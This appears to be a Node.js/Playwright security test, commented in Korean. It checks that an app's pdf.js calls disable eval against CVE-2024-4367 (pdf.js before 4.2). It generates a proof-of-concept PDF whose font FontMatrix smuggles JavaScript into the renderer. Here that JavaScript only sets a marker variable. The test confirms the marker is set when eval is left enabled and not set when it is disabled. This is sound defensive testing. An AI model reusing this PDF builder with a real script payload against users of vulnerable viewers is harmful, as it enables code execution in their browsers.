// 악성 PDF 가 앱 권한으로 코드를 실행하지 못하는지 (CVE-2024-4367 · pdf.js 4.2 미만) — node scripts/check-pdf-eval.mjs
//   ① 앱의 getDocument 호출이 전부 isEvalSupported:false 를 넘기는가
//   ② 무해한 시험 PDF(FontMatrix 에 window.__x=1 만 숨김)로 실제 재현 — 옵션이 없으면 실행되고, 있으면 안 돼야 한다
//      ★옵션 없는 쪽이 실행되지 않으면 시험 PDF 가 헛도는 것이므로 실패로 친다
import { readdirSync, readFileSync } from 'node:fs';
import { chromium } from 'playwright-core';

const JS = new URL('../public/js/', import.meta.url), CDN = 'https://cdnjs.cloudflare.com/ajax/libs/pdf.js/2.16.105/';
let bad = 0;
const check = (ok, name) => { if (!ok) bad++; console.log(ok ? 'PASS' : 'FAIL', name); };

const objs = ['<</Type/Catalog/Pages 2 0 R>>', '<</Type/Pages/Kids[3 0 R]/Count 1>>', '<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 200]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>',
 (() => { const c = 'BT /F1 40 Tf 5 Tr 20 100 Td (A) Tj ET'; return `<</Length ${c.length}>>stream\n${c}\nendstream`; })(),
 '<</Type/Font/Subtype/Type1/BaseFont/Poc/FirstChar 65/LastChar 65/Widths[600]/FontDescriptor 6 0 R/Encoding/WinAnsiEncoding>>',
 '<</Type/FontDescriptor/FontName/Poc/Flags 4/FontBBox[0 0 1000 1000]/ItalicAngle 0/Ascent 800/Descent -200/CapHeight 700/StemV 80/FontFile 7 0 R>>'];
// 최소 Type1 글꼴 — eexec 암호화(키 55665) + charstring(키 4330)
const enc = (b, r) => { const o = []; for (const x of b) { const c = x ^ (r >> 8); r = ((c + r) * 52845 + 22719) & 0xffff; o.push(c); } return Buffer.from(o); };
const num = n => n >= -107 && n <= 107 ? [n + 139] : (n >= 108 ? [((n - 108) >> 8) + 247, (n - 108) & 255] : [((-n - 108) >> 8) + 251, (-n - 108) & 255]);
const cs = a => enc(Buffer.from([0, 0, 0, 0, ...a]), 4330);
const A = cs([...num(0), ...num(600), 13, ...num(100), ...num(0), 21, ...num(400), 6, ...num(700), 7, ...num(-400), 6, 9, 14]), N = cs([...num(0), ...num(600), 13, 14]);
const priv = Buffer.concat([Buffer.from([0, 0, 0, 0]), Buffer.from('dup /Private 8 dict dup begin /RD {string currentfile exch readstring pop} executeonly def /ND {def} def /NP {put} def /BlueValues [] def /lenIV 4 def /Subrs 0 array ND 2 index /CharStrings 2 dict dup begin\n'),
 Buffer.from(`/.notdef ${N.length} RD `), N, Buffer.from(` ND\n/A ${A.length} RD `), A, Buffer.from(' ND\nend end readonly put noaccess put dup /FontName get exch definefont pop mark currentfile closefile\n')]);
const clear = Buffer.from('%!PS-AdobeFont-1.0: Poc\n11 dict begin /FontName /Poc def /PaintType 0 def /FontType 1 def /Encoding StandardEncoding def /FontBBox {0 0 1000 1000} readonly def currentdict end currentfile eexec\n');
const ff = Buffer.concat([clear, enc(priv, 55665), Buffer.from('\n' + '0'.repeat(64) + '\ncleartomark\n')]);
const build = matrix => { const o = objs.map(x => Buffer.from(x, 'latin1')); o[4] = Buffer.from(objs[4].replace('/Encoding', `/FontMatrix ${matrix}/Encoding`), 'latin1');
  o.push(Buffer.concat([Buffer.from(`<</Length ${ff.length}/Length1 ${clear.length}/Length2 ${priv.length}/Length3 76>>stream\n`), ff, Buffer.from('\nendstream')]));
  const parts = [Buffer.from('%PDF-1.4\n')], off = []; let n = 9; o.forEach((b, i) => { off.push(n); const x = Buffer.concat([Buffer.from(`${i + 1} 0 obj\n`), b, Buffer.from('\nendobj\n')]); parts.push(x); n += x.length; });
  parts.push(Buffer.from(`xref\n0 ${o.length + 1}\n0000000000 65535 f \n${off.map(x => String(x).padStart(10, '0') + ' 00000 n \n').join('')}trailer<</Size ${o.length + 1}/Root 1 0 R>>\nstartxref\n${n}\n%%EOF`)); return Buffer.concat(parts); };
const pdf = build('[1 2 3 4 5 (1\\); window.__x = 1; void\\(0)]');

async function main() {
    const calls = readdirSync(JS, { recursive: true }).filter(f => f.endsWith('.js'))
        .flatMap(f => (readFileSync(new URL(f.replaceAll('\\', '/'), JS), 'utf8').match(/\.getDocument\(\{.*/g) || []).map(line => [f, line]));
    check(calls.length > 0 && calls.every(([, line]) => /isEvalSupported:\s*false/.test(line)), `① PDF 여는 곳 ${calls.length}군데 전부 isEvalSupported:false`);
    const browser = await chromium.launch({ channel: 'msedge' });
    try {
        for (const [name, opt, want] of [['② 옵션 없음 — 숨긴 코드가 실행된다(시험 PDF 가 유효하다는 뜻)', {}, true], ['② isEvalSupported:false — 실행되지 않는다', { isEvalSupported: false }, false]]) {
            const page = await browser.newPage();
            await page.goto('about:blank');
            await page.addScriptTag({ url: CDN + 'pdf.min.js' });
            const ran = await page.evaluate(async ([data, opt, cdn]) => {
                pdfjsLib.GlobalWorkerOptions.workerSrc = cdn + 'pdf.worker.min.js';
                const doc = await pdfjsLib.getDocument({ data: Uint8Array.from(atob(data), c => c.charCodeAt(0)), ...opt }).promise;
                const pg = await doc.getPage(1), viewport = pg.getViewport({ scale: 1 });
                await pg.render({ canvasContext: document.createElement('canvas').getContext('2d'), viewport }).promise;
                return window.__x === 1;
            }, [pdf.toString('base64'), opt, CDN]);
            check(ran === want, name);
            await page.close();
        }
    } finally { await browser.close(); }
}
main().catch(e => { console.error(e); bad++; }).finally(() => { process.exitCode = bad ? 1 : 0; });
